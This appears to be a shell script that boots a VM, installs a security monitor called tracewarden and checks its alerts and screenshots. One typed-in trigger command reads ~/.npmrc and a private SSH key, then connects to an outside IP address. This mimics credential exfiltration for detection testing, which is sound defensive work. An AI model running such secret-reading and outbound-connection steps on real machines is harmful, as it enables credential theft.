gh run download $(cat full/run-id) -n rpm -D /tmp/rpm || exit 1; find /tmp/rpm -mindepth 2 -name '*.rpm' -exec mv -t /tmp/rpm {} +; ls /tmp/rpm
qemu-img create -q -f qcow2 -b $V/base.qcow2 -F qcow2 $V/os.qcow2; boot $V/os.qcow2
scp $O -i $V/key -P 2222 full/guest.sh full/story.sh full/ui.py /tmp/rpm/*.rpm root@127.0.0.1:/root/
g(){ r "bash /root/guest.sh $*"; }; p(){ echo "######## $1"; r "bash /root/story.sh $*"; }
desk(){ for i in $(seq 60); do a 'systemctl --user is-active graphical-session.target' 2>/dev/null | grep -q ^active && return; sleep 3; done; echo "NO DESKTOP"; }
type_(){ local c; while read -r c; do mon sendkey $c >/dev/null; sleep .12; done < <(python3 - "$1" <<'P'
import sys
m={' ':'spc','-':'minus','.':'dot','/':'slash',';':'semicolon','~':'shift-grave_accent','_':'shift-minus','"':'shift-apostrophe',"'":'apostrophe','=':'equal','>':'shift-dot','(':'shift-9',')':'shift-0',',':'comma','|':'shift-backslash','&':'shift-7'}
for c in sys.argv[1]: print(m.get(c, c if c.islower() or c.isdigit() else 'shift-'+c.lower()))
P
); }
open(){ a 'pkill tracewarden-app; sleep 1; systemd-run --user --collect -q --unit=app$RANDOM tracewarden-app '"$*"; sleep 12; }
r 'dnf -y -q install glibc-langpack-fr psmisc >/dev/null 2>&1; localectl set-locale LANG=fr_FR.UTF-8'
g install | tail -5; a 'systemctl --user enable tracewarden-notify'; r reboot; sleep 15; up; desk; sleep 30; for i in 1 2 3; do mon sendkey esc >/dev/null; sleep 2; done
p far; p npm
a 'systemd-run --user --collect -q --unit=term$RANDOM ptyxis --new-window'; sleep 8; type_ "cat .npmrc > /dev/null; python3 -c 'import os;open(os.path.expanduser(\"~/.ssh/id_ed25519\")).read();import socket;socket.create_connection((\"203.0.113.7\",443))'"; mon sendkey ret >/dev/null; sleep 5; shot 0-term; p term
open --show alert/$(r "tracewarden status --json | jq -r '.alerts.latest[0].seq'"); shot 1-story
p old; p quiet; p tell
sudo pkill qemu
